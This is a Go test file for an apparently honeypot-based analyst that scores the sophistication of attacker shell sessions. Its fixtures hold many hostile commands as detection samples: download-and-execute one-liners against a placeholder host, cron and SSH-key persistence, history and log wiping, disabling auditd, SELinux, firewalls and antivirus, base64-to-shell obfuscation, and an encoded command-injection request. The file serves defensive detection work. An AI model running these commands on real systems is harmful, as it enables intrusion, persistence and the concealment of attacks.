package analyst

import (
	"encoding/base64"
	"encoding/json"
	"slices"
	"strings"
	"testing"

	"github.com/harperaa/gideon/v3/internal/analysis"
	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/harperaa/gideon/v3/internal/staticreport"
	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// The bot sends everything in one line. The operator goes step by step.
const botOneLiner = "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget http://192.0.2.1/a.sh; chmod 777 a.sh; sh a.sh; rm -rf a.sh"

var operatorTexts = []string{
	"uname -a", "cat /etc/os-release", "wget -q http://192.0.2.1/agent -O /dev/shm/agent", "chmod +x /dev/shm/agent", "/dev/shm/agent",
	"(crontab -l 2>/dev/null; echo '@reboot /dev/shm/agent') | crontab -", "history -c",
}

func commandSession(texts ...string) *session {
	s := testSession()
	s.commands = sequence(texts, make([]int, max(len(texts)-1, 0))...)
	s.interactions = len(texts)
	return s
}

func estimateOf(s *session) *tracer.AnalysisSophistication {
	return ruleSophistication(s, &tracer.Analysis{}, nil)
}

func TestSophistication_Patterns(t *testing.T) {
	encoded := base64.StdEncoding.EncodeToString([]byte("curl http://192.0.2.1/a.sh"))
	for reason, texts := range map[string]struct{ with, without []string }{
		reasonEvasion: {
			with: []string{
				"history -c", "history -cw", "unset HISTFILE", "export HISTFILE=/dev/null", "HISTSIZE=0", "set +o history",
				"> ~/.bash_history", "cat /dev/null > /root/.bash_history", "rm -f ~/.bash_history",
				"echo > /var/log/wtmp", "rm -rf /var/log/auth.log",
				"touch -r /bin/ls /tmp/a", "touch -d '2020-01-01' /tmp/a",
				"setenforce 0", "systemctl stop auditd", "systemctl disable --now ufw", "service rsyslog stop",
				"iptables -F", "pkill -9 clamd", "Set-MpPreference -DisableRealtime 1",
			},
			without: []string{
				"history", "cat ~/.bash_history", "cat ~/.bash_history 2>/dev/null", "cat /var/log/auth.log", "touch /tmp/a",
				"./a >> /var/log/a.log", "systemctl status auditd", "systemctl stop nginx", "iptables -L",
				"ls /var/log; rm /tmp/a; echo $HISTFILE",
			},
		},
		reasonPersistence: {
			with: []string{
				"crontab -e", "crontab /tmp/entries", "echo '* * * * * /tmp/a' | crontab -", "echo '* * * * * /tmp/a' | crontab",
				"echo '* * * * * root /tmp/a' > /etc/cron.d/a",
				"echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys", "echo key | tee -a /root/.ssh/authorized_keys",
				"cp a.service /etc/systemd/system/a.service", "systemctl enable a", "systemctl --now enable a",
				"echo /tmp/a >> /etc/rc.local", "echo /tmp/a >> ~/.bashrc", "echo /tmp/a >> /etc/profile",
			},
			without: []string{
				"crontab -l", "crontab -l 2>/dev/null", "crontab -r", "cat /etc/crontab /etc/passwd",
				"cat ~/.ssh/authorized_keys", "cp /root/.bashrc /tmp/copy",
				"cat ~/.bashrc 2>/dev/null; ls /etc/systemd/system/ > /tmp/a",
			},
		},
		reasonObfuscation: {
			with: []string{
				"echo " + encoded + " | base64 -d | sh", "echo " + encoded + " | base64 --decode | bash",
				`eval "$(echo ` + encoded + ` | base64 -d)"`, `bash -c "$(echo aWQ= | base64 -d)"`,
				"echo 6964 | xxd -r -p | sh", `python3 -c 'import base64;exec(base64.b64decode("aWQ="))'`,
				"powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0A",
			},
			without: []string{
				"echo " + encoded + " | base64 -d", "curl http://192.0.2.1/a.sh | sh", "eval $(ssh-agent)", "python3 -c 'print(1)'",
			},
		},
		reasonMultiStageChain: {
			with: []string{
				"id; wget http://192.0.2.1/a; chmod +x a",
				"ls && curl -O http://192.0.2.1/a && chmod 755 a",
				"cat /proc/cpuinfo; curl http://192.0.2.1/a | bash",
				"uname -a; /bin/busybox tftp -g -r a 192.0.2.1; ./a",
				"sudo id; sudo wget http://192.0.2.1/a.py; python3 a.py",
			},
			without: []string{
				"wget http://192.0.2.1/a; chmod +x a; ./a; id",
				"wget http://192.0.2.1/a; id; chmod +x a",
				"id; wget http://192.0.2.1/a; chmod 600 a",
				"id; which wget curl; sh",
				"uname -a; cat /etc/passwd",
			},
		},
		reasonCommoditySequence: {
			with: []string{
				botOneLiner, "/bin/busybox SYNTH", "curl http://192.0.2.1/a.sh | sh",
				"tftp -g -r a.mips x; tftp -g -r a.arm7 x; tftp -g -r a.sh4 x",
			},
			without: []string{"/bin/busybox wget http://192.0.2.1/a", "wget http://192.0.2.1/a.x86_64", "uname -a"},
		},
	} {
		for _, text := range texts.with {
			assert.Contains(t, estimateOf(commandSession(text)).Reasons, reason, text)
		}
		for _, text := range texts.without {
			assert.NotContains(t, estimateOf(commandSession(text)).Reasons, reason, text)
		}
	}
}

func TestSophistication_Sessions(t *testing.T) {
	for name, tc := range map[string]struct {
		texts   []string
		level   string
		score   float64
		reasons []string
	}{
		"bot one-liner": {
			[]string{botOneLiner}, tracer.SophisticationLow, 0, []string{reasonSingleCommand, reasonCommoditySequence},
		},
		"telnet loader": {
			[]string{"enable", "system", "shell", "sh", "/bin/busybox SYNTH"}, tracer.SophisticationLow, 0, []string{reasonCommoditySequence},
		},
		"nothing special": {[]string{"id", "ls"}, tracer.SophisticationLow, 0, nil},
		"single command":  {[]string{"id"}, tracer.SophisticationLow, 0, []string{reasonSingleCommand}},
		"chain and persistence": {
			operatorTexts[:6], tracer.SophisticationMedium, 0.5, []string{reasonPersistence, reasonMultiStageChain},
		},
		"operator": {
			operatorTexts, tracer.SophisticationHigh, 0.75, []string{reasonEvasion, reasonPersistence, reasonMultiStageChain},
		},
		"one-liner in a longer session": {
			[]string{"id", "wget http://192.0.2.1/a; chmod +x a; ./a", "history -c"},
			tracer.SophisticationMedium, 0.5, []string{reasonEvasion, reasonMultiStageChain},
		},
	} {
		t.Run(name, func(t *testing.T) {
			got := estimateOf(commandSession(tc.texts...))
			assert.Equal(t, &tracer.AnalysisSophistication{Level: tc.level, Score: tc.score, Reasons: tc.reasons, Heuristic: true}, got)
		})
	}
	assert.Nil(t, estimateOf(testSession("[used a planted decoy secret]")), "neither commands nor requests")
}

func TestSophistication_Requests(t *testing.T) {
	s := testSession()
	s.requests = []string{"GET /?cmd=x%3Bid%3Bwget+http%3A%2F%2F192.0.2.1%2Fa%3Bchmod+%2Bx+a\nUser-Agent: 100%", "POST /\n\nhistory -c"}
	assert.Equal(t, []string{reasonEvasion, reasonMultiStageChain, reasonCommoditySequence}, estimateOf(s).Reasons)
}

func TestSophistication_ErrorRecovery(t *testing.T) {
	for name, tc := range map[string]struct {
		texts  []string
		failed int // position, or -1
		want   bool
	}{
		"wget, then curl":        {[]string{"wget http://192.0.2.1/a", "curl -O http://192.0.2.1/a"}, 0, true},
		"python, then python3":   {[]string{"python a.py", "ls", "python3 a.py"}, 0, true},
		"nothing failed":         {[]string{"wget http://192.0.2.1/a", "curl -O http://192.0.2.1/a"}, -1, false},
		"the same program again": {[]string{"wget http://192.0.2.1/a", "wget http://192.0.2.1/b"}, 0, false},
		"another goal":           {[]string{"wget http://192.0.2.1/a", "python3 -V"}, 0, false},
		"too late":               {[]string{"wget http://192.0.2.1/a", "id", "ls", "w", "curl -O http://192.0.2.1/a"}, 0, false},
		"the last one failed":    {[]string{"id", "wget http://192.0.2.1/a"}, 1, false},
	} {
		t.Run(name, func(t *testing.T) {
			s := commandSession(tc.texts...)
			if tc.failed >= 0 {
				s.commands[tc.failed].failed = true
			}
			assert.Equal(t, tc.want, slices.Contains(estimateOf(s).Reasons, reasonErrorRecovery))
		})
	}
	assert.True(t, failedReply("bash: wget: command not found"))
	assert.True(t, failedReply("sh: 1: wget: Not found"))
	assert.True(t, failedReply("rm: cannot remove 'a': Operation not permitted"))
	assert.True(t, failedReply("bash: fork: Resource temporarily unavailable"), "of a decoy without its model")
	assert.False(t, failedReply("Linux host 6.1.0"))
	assert.False(t, failedReply(strings.Repeat("x", maxFailureBytes)+"command not found"), "only the start is searched")
}

func TestSophistication_TechniquesAndTactics(t *testing.T) {
	stages := []string{parser.StageScan, parser.StageEnumeration, parser.StageCredential, parser.StageDownload}
	for name, tc := range map[string]struct {
		techniques, stages, want []string
	}{
		"many of both":                  {[]string{"T1082", "T1105", "T1059.004", "T1053.003", "T1070"}, nil, []string{reasonManyTechniques, reasonManyTactics}},
		"sub-techniques count once":     {[]string{"T1059", "T1059.004", "T1059.006", "AML.T0051.000", "AML.T0051.001"}, nil, nil},
		"many techniques of one tactic": {[]string{"T1082", "T1083", "T1033", "T1057", "T1016"}, nil, []string{reasonManyTechniques}},
		"four tactics with ATLAS":       {[]string{"AML.T0006.002", "AML.T0040", "AML.T0051", "AML.T0055"}, nil, []string{reasonManyTactics}},
		"unknown to the table":          {[]string{"T9991", "T9992", "T9993", "T9994"}, nil, nil},
		"stages without techniques":     {nil, stages, []string{reasonManyTactics}},
		"techniques replace stages":     {[]string{"T1082"}, stages, nil},
		"download and upload are one":   {nil, []string{parser.StageScan, parser.StageDownload, parser.StageUpload, parser.StageCommand, parser.StageConnect}, nil},
	} {
		t.Run(name, func(t *testing.T) {
			s := commandSession("id", "ls")
			s.stages = tc.stages
			got := ruleSophistication(s, &tracer.Analysis{Techniques: tc.techniques}, nil)
			assert.Equal(t, tc.want, got.Reasons)
		})
	}
	for id := range techniqueTactics {
		assert.Regexp(t, `^(T1[0-9]{3}|AML\.T[0-9]{4})$`, id)
		assert.True(t, knownTechnique(id), id)
	}
}

func TestSophistication_Adaptive(t *testing.T) {
	result := &tracer.Analysis{Automation: &tracer.AnalysisAutomation{Reasons: []string{reasonAdaptiveCommands}}}
	got := ruleSophistication(commandSession("id", "ls"), result, nil)
	assert.Equal(t, []string{reasonAdaptiveCommands}, got.Reasons)
	assert.InDelta(t, 0.05, got.Score, 0)
}

func TestSophistication_Payload(t *testing.T) {
	report := func(risk int, rules ...string) *analysis.Report {
		r := &analysis.Report{Static: &staticreport.Report{RiskScore: risk}}
		for _, rule := range rules {
			r.Rules = append(r.Rules, analysis.RuleMatch{Name: rule})
		}
		return r
	}
	for name, tc := range map[string]struct {
		reports           []*analysis.Report
		custom, commodity bool
	}{
		"none":              {nil, false, false},
		"high risk":         {[]*analysis.Report{report(customRiskScore)}, true, false},
		"low risk":          {[]*analysis.Report{report(customRiskScore - 1)}, false, false},
		"a rule matched":    {[]*analysis.Report{report(90, "synthetic")}, false, true},
		"custom goes first": {[]*analysis.Report{report(90, "synthetic"), report(90)}, true, false},
		"old report":        {[]*analysis.Report{{Rules: []analysis.RuleMatch{{Name: "synthetic"}}}}, false, false},
	} {
		custom, commodity := payloadOrigin(tc.reports)
		assert.Equal(t, tc.custom, custom, name)
		assert.Equal(t, tc.commodity, commodity, name)
	}
}

func TestSophistication_PayloadOfSession(t *testing.T) {
	config := testConfig()
	config.ReportsDirectory = reportsDir(t)
	stored := testReport()
	stored.Static = &staticreport.Report{RiskScore: 60}
	writeReport(t, config.ReportsDirectory, stored)
	a, _, _ := testAnalyst(t, config, validReply)

	a.Observe(command("s1", "id"))
	for _, sha256 := range []string{testSHA256, testSHA256, strings.Repeat("a", 64)} {
		upload := command("s1", "")
		upload.Artifact = &tracer.Artifact{SHA256: sha256}
		a.Observe(upload)
	}
	s, found := a.sessions.find("s1")
	require.True(t, found)
	assert.Equal(t, []string{testSHA256, strings.Repeat("a", 64)}, s.artifacts, "each file once")
	assert.Contains(t, a.analyzeSession(&s).Analysis.Sophistication.Reasons, reasonCustomPayload)

	a.config.ReportsDirectory = ""
	assert.NotContains(t, a.analyzeSession(&s).Analysis.Sophistication.Reasons, reasonCustomPayload)
}

func TestTracker_SophisticationInput(t *testing.T) {
	tr := testTracker(newClock(), 50)
	for i, stage := range []string{parser.StageScan, parser.StageScan, "", parser.StageDownload} {
		event := command("s1", "wget http://192.0.2.1/a")
		event.Stage = stage
		if i == 0 {
			event.CommandOutput = "bash: wget: command not found"
		}
		tr.observe(event)
	}
	s, found := tr.find("s1")
	require.True(t, found)
	assert.Equal(t, []string{parser.StageScan, parser.StageDownload}, s.stages)
	assert.True(t, s.commands[0].failed)
	assert.False(t, s.commands[1].failed)
	assert.Empty(t, s.requests)

	tr.observe(httpRequest("r1", "192.0.2.1"))
	s, found = tr.find("r1")
	require.True(t, found)
	assert.Equal(t, s.entries, s.requests)
	assert.Empty(t, s.commands)
}

func TestSophistication_Levels(t *testing.T) {
	for points, want := range map[int]string{
		0: tracer.SophisticationLow, 33: tracer.SophisticationLow,
		34: tracer.SophisticationMedium, 66: tracer.SophisticationMedium,
		67: tracer.SophisticationHigh, 100: tracer.SophisticationHigh,
	} {
		assert.Equal(t, want, levelOf(points), points)
	}
	var estimate tracer.AnalysisSophistication
	setSophistication(&estimate, 130)
	assert.InDelta(t, 1, estimate.Score, 0)
	setSophistication(&estimate, -30)
	assert.InDelta(t, 0, estimate.Score, 0)
}

func TestCombineSophistication(t *testing.T) {
	for name, tc := range map[string]struct {
		rule  int
		model *modelSophistication
		level string
		score float64
		moved bool
	}{
		"no estimate":         {50, nil, tracer.SophisticationMedium, 0.5, false},
		"agrees":              {50, &modelSophistication{"medium", 0.5}, tracer.SophisticationMedium, 0.5, false},
		"a little higher":     {50, &modelSophistication{"medium", 0.54}, tracer.SophisticationMedium, 0.54, true},
		"raise is limited":    {50, &modelSophistication{"high", 1}, tracer.SophisticationMedium, 0.6, true},
		"lowering is limited": {50, &modelSophistication{"low", 0}, tracer.SophisticationMedium, 0.35, true},
		"changes the level":   {60, &modelSophistication{"high", 0.9}, tracer.SophisticationHigh, 0.7, true},
		"stays above zero":    {5, &modelSophistication{"low", 0}, tracer.SophisticationLow, 0, true},
		"stays below one":     {95, &modelSophistication{"high", 1}, tracer.SophisticationHigh, 1, true},
	} {
		t.Run(name, func(t *testing.T) {
			got := &tracer.AnalysisSophistication{Reasons: []string{reasonEvasion}, Heuristic: true}
			setSophistication(got, tc.rule)
			combineSophistication(got, tc.model)
			want := []string{reasonEvasion}
			if tc.moved {
				want = append(want, reasonModelJudgement)
			}
			assert.Equal(t, &tracer.AnalysisSophistication{Level: tc.level, Score: tc.score, Reasons: want, Heuristic: true}, got)
		})
	}
	combineSophistication(nil, &modelSophistication{"high", 1}) // a session without commands
}

func TestParseSophistication(t *testing.T) {
	schema, err := compileSchema("sophistication", sophisticationSchema)
	require.NoError(t, err)
	assert.Equal(t, &modelSophistication{"high", 0.67},
		parseSophistication(schema, json.RawMessage(`{"level":"high","score":0.67,"reasons":["evasion"]}`)))
	for _, raw := range []string{
		"", "null", "[]", `"high"`, `{"level":"high"}`, `{"score":1}`, `{"level":"expert","score":1}`,
		`{"level":"high","score":1.5}`, `{"level":"high","score":"1"}`, `{"level":"high","score":1,"reasons":"x"}`,
		`{"level":"high","score":1,"note":"x"}`, `{"level":"high","score":0.2}`, `{"level":"low","score":0.34}`,
	} {
		assert.Nil(t, parseSophistication(schema, json.RawMessage(raw)), raw)
	}
}

func TestAnalyst_Sophistication(t *testing.T) {
	const reply = `{"summary":"s","intent":"i","risk":"low","sophistication":`
	rules := []string{reasonEvasion, reasonPersistence, reasonMultiStageChain}
	for name, tc := range map[string]struct {
		reply   string
		noModel bool
		score   float64
		reasons []string
	}{
		"with the model": {
			reply + `{"level":"high","score":1,"reasons":["custom_payload","<b>free text</b>"]}}`, false, 0.85,
			append(rules[:3:3], reasonModelJudgement),
		},
		"invalid estimate": {reply + `{"level":"expert"}}`, false, 0.75, rules},
		"invalid reply":    {`{"summary":"s"}`, false, 0.75, rules},
		"without a model":  {"", true, 0.75, rules},
	} {
		t.Run(name, func(t *testing.T) {
			a, fake, _ := testAnalyst(t, testConfig(), tc.reply)
			if tc.noModel {
				a.model = nil
			}
			got := a.analyzeSession(commandSession(operatorTexts...)).Analysis
			assert.Equal(t, &tracer.AnalysisSophistication{
				Level: tracer.SophisticationHigh, Score: tc.score, Reasons: tc.reasons, Heuristic: true,
			}, got.Sophistication)
			if !tc.noModel {
				assert.Contains(t, fake.sent[0][0].Content, `"sophistication"`)
			}
		})
	}
}

func TestSophistication_JSON(t *testing.T) {
	data, err := json.Marshal(tracer.Analysis{Status: "ok", Summary: "s", Sophistication: &tracer.AnalysisSophistication{
		Level: tracer.SophisticationMedium, Score: 0.5, Reasons: []string{reasonEvasion}, Heuristic: true,
	}})
	require.NoError(t, err)
	assert.JSONEq(t, `{"Status":"ok","Summary":"s",
		"Sophistication":{"Level":"medium","Score":0.5,"Reasons":["evasion"],"Heuristic":true}}`, string(data))

	data, err = json.Marshal(tracer.AnalysisSophistication{Level: tracer.SophisticationLow, Heuristic: true})
	require.NoError(t, err)
	assert.JSONEq(t, `{"Level":"low","Score":0,"Heuristic":true}`, string(data))
}
